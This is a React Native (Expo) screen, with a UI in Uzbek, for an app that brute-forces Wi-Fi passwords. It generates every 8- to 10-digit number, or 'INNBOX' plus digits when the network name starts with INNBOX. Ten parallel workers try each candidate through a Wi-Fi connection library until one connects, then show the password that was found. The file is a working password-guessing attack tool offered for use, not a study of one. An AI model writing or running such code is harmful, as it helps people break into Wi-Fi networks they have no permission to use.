import * as Haptics from "expo-haptics";
import { router, useLocalSearchParams } from "expo-router";
import React, { useCallback, useEffect, useRef, useState } from "react";
import {
  Alert,
  BackHandler,
  Platform,
  ScrollView,
  StyleSheet,
  Text,
  TouchableOpacity,
  View,
} from "react-native";
import { useSafeAreaInsets } from "react-native-safe-area-context";

import { useColors } from "@/hooks/useColors";
import { formatTime, stageName, totalPasswordCount } from "@/utils/passwordGenerator";

const WORKERS = 10;

const WORKER_COLORS = [
  "#22C55E", "#38BDF8", "#F59E0B", "#EF4444", "#A78BFA",
  "#EC4899", "#14B8A6", "#F97316", "#6366F1", "#84CC16",
];

interface WorkerState {
  id: number;
  current: string;
  tried: number;
  done: boolean;
}

function* passwordGenerator(ssid: string): Generator<{ password: string; stage: 1|2|3; digits: 8|9|10 }> {
  const isInnbox = ssid.toUpperCase().startsWith("INNBOX");
  if (isInnbox) {
    for (let n = 1_000_000_000; n <= 9_999_999_999; n++) {
      yield { password: `INNBOX${n}`, stage: 1, digits: 10 };
    }
  } else {
    for (let n = 1_000_000_000; n <= 9_999_999_999; n++) {
      yield { password: String(n), stage: 1, digits: 10 };
    }
    for (let n = 100_000_000; n <= 999_999_999; n++) {
      yield { password: String(n), stage: 2, digits: 9 };
    }
    for (let n = 10_000_000; n <= 99_999_999; n++) {
      yield { password: String(n), stage: 3, digits: 8 };
    }
  }
}

async function tryWifiPassword(WifiMgr: any, ssid: string, password: string): Promise<boolean> {
  try {
    await WifiMgr.connectToProtectedSSID(ssid, password, false, false);
    await new Promise((r) => setTimeout(r, 2500));
    const cur = await WifiMgr.getCurrentWifiSSID();
    const clean = typeof cur === "string" ? cur.replace(/^"|"$/g, "") : "";
    return clean === ssid;
  } catch {
    return false;
  }
}

// Fast demo mode - no actual WiFi attempts
async function tryDemo(): Promise<boolean> {
  await new Promise((r) => setTimeout(r, 1));
  return false;
}

export default function TestingScreen() {
  const colors = useColors();
  const insets = useSafeAreaInsets();
  const { ssid } = useLocalSearchParams<{ ssid: string }>();
  const topPad = Platform.OS === "web" ? Math.max(insets.top, 67) : insets.top;
  const bottomPad = Platform.OS === "web" ? 34 : insets.bottom;

  const [workers, setWorkers] = useState<WorkerState[]>(
    Array.from({ length: WORKERS }, (_, i) => ({ id: i, current: "...", tried: 0, done: false }))
  );
  const [totalTried, setTotalTried] = useState(0);
  const [currentStage, setCurrentStage] = useState<1|2|3>(1);
  const [currentDigits, setCurrentDigits] = useState<8|9|10>(10);
  const [elapsed, setElapsed] = useState(0);
  const [paused, setPaused] = useState(false);
  const [finished, setFinished] = useState(false);

  const foundRef = useRef(false);
  const pauseRef = useRef(false);
  const cancelRef = useRef(false);
  const startRef = useRef(Date.now());
  const triedRef = useRef<number[]>(new Array(WORKERS).fill(0));

  const handleStop = useCallback(() => {
    Alert.alert("To'xtatish", "Bosh sahifaga qaytasizmi?", [
      { text: "Yo'q", style: "cancel" },
      {
        text: "Ha",
        style: "destructive",
        onPress: () => { cancelRef.current = true; router.replace("/"); },
      },
    ]);
  }, []);

  useEffect(() => {
    if (Platform.OS !== "android") return;
    const sub = BackHandler.addEventListener("hardwareBackPress", () => {
      handleStop();
      return true;
    });
    return () => sub.remove();
  }, [handleStop]);

  useEffect(() => {
    const timer = setInterval(
      () => setElapsed(Math.floor((Date.now() - startRef.current) / 1000)),
      1000
    );

    (async () => {
      let WifiMgr: any = null;
      if (Platform.OS === "android") {
        try { WifiMgr = (await import("react-native-wifi-reborn")).default; } catch {}
      }

      const tryFn = WifiMgr
        ? (p: string) => tryWifiPassword(WifiMgr, ssid, p)
        : () => tryDemo();

      const gen = passwordGenerator(ssid || "");
      const queue: { password: string; stage: 1|2|3; digits: 8|9|10 }[] = [];
      let queueDone = false;

      const fillQueue = () => {
        while (queue.length < 5000 && !queueDone) {
          const next = gen.next();
          if (next.done) { queueDone = true; break; }
          queue.push(next.value);
        }
      };
      fillQueue();

      const workerTasks = Array.from({ length: WORKERS }, (_, wId) =>
        (async () => {
          while (!cancelRef.current && !foundRef.current) {
            if (queue.length === 0) {
              if (queueDone) break;
              fillQueue();
              await new Promise((r) => setTimeout(r, 5));
              continue;
            }

            while (pauseRef.current) {
              await new Promise((r) => setTimeout(r, 200));
              if (cancelRef.current) return;
            }

            const entry = queue.shift()!;
            const ok = await tryFn(entry.password);
            triedRef.current[wId]++;

            if (ok && !foundRef.current) {
              foundRef.current = true;
              const totalDone = triedRef.current.reduce((a, b) => a + b, 0);
              if (Platform.OS !== "web") {
                Haptics.notificationAsync(Haptics.NotificationFeedbackType.Success);
              }
              clearInterval(timer);
              router.replace({
                pathname: "/success",
                params: { password: entry.password, ssid, triedCount: String(totalDone) },
              });
              return;
            }

            // UI refresh every 200 tries per worker (less overhead)
            if (triedRef.current[wId] % 200 === 0) {
              const totalDone = triedRef.current.reduce((a, b) => a + b, 0);
              setTotalTried(totalDone);
              setCurrentStage(entry.stage);
              setCurrentDigits(entry.digits);
              const localTried = triedRef.current[wId];
              setWorkers((prev) =>
                prev.map((w) => w.id === wId ? { ...w, current: entry.password, tried: localTried } : w)
              );
            }

            if (queue.length < 1000) fillQueue();
          }
          setWorkers((prev) => prev.map((w) => w.id === wId ? { ...w, done: true } : w));
        })()
      );

      await Promise.all(workerTasks);
      clearInterval(timer);
      if (!foundRef.current && !cancelRef.current) {
        setFinished(true);
        if (Platform.OS !== "web") {
          Haptics.notificationAsync(Haptics.NotificationFeedbackType.Error);
        }
      }
    })();

    return () => {
      clearInterval(timer);
      cancelRef.current = true;
    };
  }, [ssid]);

  const handlePause = () => {
    pauseRef.current = !pauseRef.current;
    setPaused((v) => !v);
  };

  const total = totalPasswordCount(ssid || "");
  const progress = Math.min(totalTried / total, 1);
  const speed = elapsed > 0 ? Math.round(totalTried / elapsed) : 0;
  const eta = speed > 0 ? Math.round((total - totalTried) / speed) : 0;

  return (
    <View style={[styles.root, { backgroundColor: colors.background }]}>
      <ScrollView contentContainerStyle={[styles.content, { paddingTop: topPad + 12, paddingBottom: bottomPad + 110 }]}>

        {/* Header */}
        <View style={styles.hRow}>
          <TouchableOpacity
            onPress={handleStop}
            style={[styles.backBtn, { backgroundColor: colors.card, borderColor: colors.border }]}
          >
            <Text style={[styles.backBtnText, { color: colors.mutedForeground }]}>✕</Text>
          </TouchableOpacity>
          <View style={{ flex: 1 }}>
            <Text style={[styles.hTitle, { color: colors.foreground }]}>Parallel Qidiruv</Text>
            <Text style={[styles.hSub, { color: colors.mutedForeground }]} numberOfLines={1}>
              {ssid} · {stageName(currentStage, currentDigits)}
            </Text>
          </View>
          <View style={[styles.speedBadge, { backgroundColor: colors.card }]}>
            <Text style={[styles.speedNum, { color: colors.primary }]}>{speed}</Text>
            <Text style={[styles.speedUnit, { color: colors.mutedForeground }]}>/s</Text>
          </View>
        </View>

        {/* Progress bar */}
        <View style={[styles.progWrap, { backgroundColor: colors.card }]}>
          <View style={[styles.progBar, { backgroundColor: colors.primary, width: `${Math.max(progress * 100, 0.3)}%` as any }]} />
        </View>

        {/* Stats */}
        <View style={styles.statsRow}>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>{(totalTried / 1_000_000).toFixed(2)}M</Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>Sinab ko'rildi</Text>
          </View>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>{formatTime(elapsed)}</Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>O'tgan vaqt</Text>
          </View>
          <View style={styles.statItem}>
            <Text style={[styles.statNum, { color: colors.foreground }]}>{eta > 0 ? formatTime(eta) : "—"}</Text>
            <Text style={[styles.statLabel, { color: colors.mutedForeground }]}>Qolgan vaqt</Text>
          </View>
        </View>

        {/* Workers */}
        <Text style={[styles.sectionLabel, { color: colors.mutedForeground }]}>{WORKERS} ta parallel oqim</Text>
        <View style={styles.workersGrid}>
          {workers.map((w, i) => (
            <View
              key={w.id}
              style={[styles.workerCard, { backgroundColor: colors.card, borderColor: colors.border, borderLeftColor: WORKER_COLORS[i] }]}
            >
              <Text style={[styles.workerLabel, { color: WORKER_COLORS[i] }]}>Oqim {w.id + 1}</Text>
              <Text style={[styles.workerCurrent, { color: w.done ? colors.mutedForeground : colors.foreground }]} numberOfLines={1}>
                {w.done ? "Tugadi" : w.current}
              </Text>
              <Text style={[styles.workerTried, { color: colors.mutedForeground }]}>{w.tried.toLocaleString()} ta</Text>
            </View>
          ))}
        </View>

        {/* Finished */}
        {finished && (
          <View style={[styles.failBox, { backgroundColor: colors.destructive + "15", borderColor: colors.destructive + "40" }]}>
            <Text style={[styles.failText, { color: colors.destructive }]}>
              ⚠ Barcha parollar tekshirildi — topilmadi.
            </Text>
            <TouchableOpacity
              style={[styles.failBtn, { borderColor: colors.border }]}
              onPress={() => { cancelRef.current = true; router.replace("/"); }}
            >
              <Text style={[styles.failBtnText, { color: colors.mutedForeground }]}>Qaytish</Text>
            </TouchableOpacity>
          </View>
        )}
      </ScrollView>

      {/* Controls */}
      <View style={[styles.controls, { backgroundColor: colors.background, borderTopColor: colors.border, paddingBottom: bottomPad + 8 }]}>
        <TouchableOpacity
          style={[styles.pauseBtn, { backgroundColor: paused ? colors.primary : colors.card }]}
          onPress={handlePause}
        >
          <Text style={[styles.pauseText, { color: paused ? "#fff" : colors.foreground }]}>
            {paused ? "▶  Davom ettirish" : "⏸  Pauza"}
          </Text>
        </TouchableOpacity>
        <TouchableOpacity
          style={[styles.stopBtn, { borderColor: colors.border }]}
          onPress={handleStop}
        >
          <Text style={[styles.stopText, { color: colors.mutedForeground }]}>■  To'xtat</Text>
        </TouchableOpacity>
      </View>
    </View>
  );
}

const styles = StyleSheet.create({
  root: { flex: 1 },
  content: { paddingHorizontal: 14, gap: 10 },

  hRow: { flexDirection: "row", alignItems: "center", gap: 12, marginBottom: 4 },
  backBtn: { width: 36, height: 36, borderRadius: 10, borderWidth: 1, alignItems: "center", justifyContent: "center" },
  backBtnText: { fontFamily: "Inter_700Bold", fontSize: 16 },
  hTitle: { fontFamily: "Inter_700Bold", fontSize: 17 },
  hSub: { fontFamily: "Inter_400Regular", fontSize: 12, marginTop: 1 },
  speedBadge: { flexDirection: "row", alignItems: "baseline", gap: 2, paddingHorizontal: 10, paddingVertical: 6, borderRadius: 10 },
  speedNum: { fontFamily: "Inter_700Bold", fontSize: 18 },
  speedUnit: { fontFamily: "Inter_400Regular", fontSize: 11 },

  progWrap: { height: 6, borderRadius: 3, overflow: "hidden" },
  progBar: { height: "100%", borderRadius: 3 },

  statsRow: { flexDirection: "row", gap: 8 },
  statItem: { flex: 1, alignItems: "center", gap: 2 },
  statNum: { fontFamily: "Inter_700Bold", fontSize: 16 },
  statLabel: { fontFamily: "Inter_400Regular", fontSize: 10 },

  sectionLabel: { fontFamily: "Inter_500Medium", fontSize: 11, textTransform: "uppercase", letterSpacing: 0.8 },

  workersGrid: { flexDirection: "row", flexWrap: "wrap", gap: 8 },
  workerCard: { width: "47%", padding: 10, borderRadius: 10, borderWidth: 1, borderLeftWidth: 3, gap: 3 },
  workerLabel: { fontFamily: "Inter_700Bold", fontSize: 11 },
  workerCurrent: { fontFamily: "Inter_500Medium", fontSize: 12 },
  workerTried: { fontFamily: "Inter_400Regular", fontSize: 10 },

  failBox: { borderRadius: 13, borderWidth: 1, padding: 16, gap: 10, alignItems: "center" },
  failText: { fontFamily: "Inter_500Medium", fontSize: 14, textAlign: "center" },
  failBtn: { paddingHorizontal: 20, paddingVertical: 8, borderRadius: 8, borderWidth: 1 },
  failBtnText: { fontFamily: "Inter_600SemiBold", fontSize: 13 },

  controls: {
    position: "absolute", bottom: 0, left: 0, right: 0,
    flexDirection: "row", gap: 10, paddingHorizontal: 14, paddingTop: 12, borderTopWidth: 1,
  },
  pauseBtn: { flex: 1, alignItems: "center", justifyContent: "center", padding: 13, borderRadius: 12 },
  pauseText: { fontFamily: "Inter_700Bold", fontSize: 14 },
  stopBtn: { alignItems: "center", justifyContent: "center", padding: 13, borderRadius: 12, borderWidth: 1 },
  stopText: { fontFamily: "Inter_600SemiBold", fontSize: 13 },
});
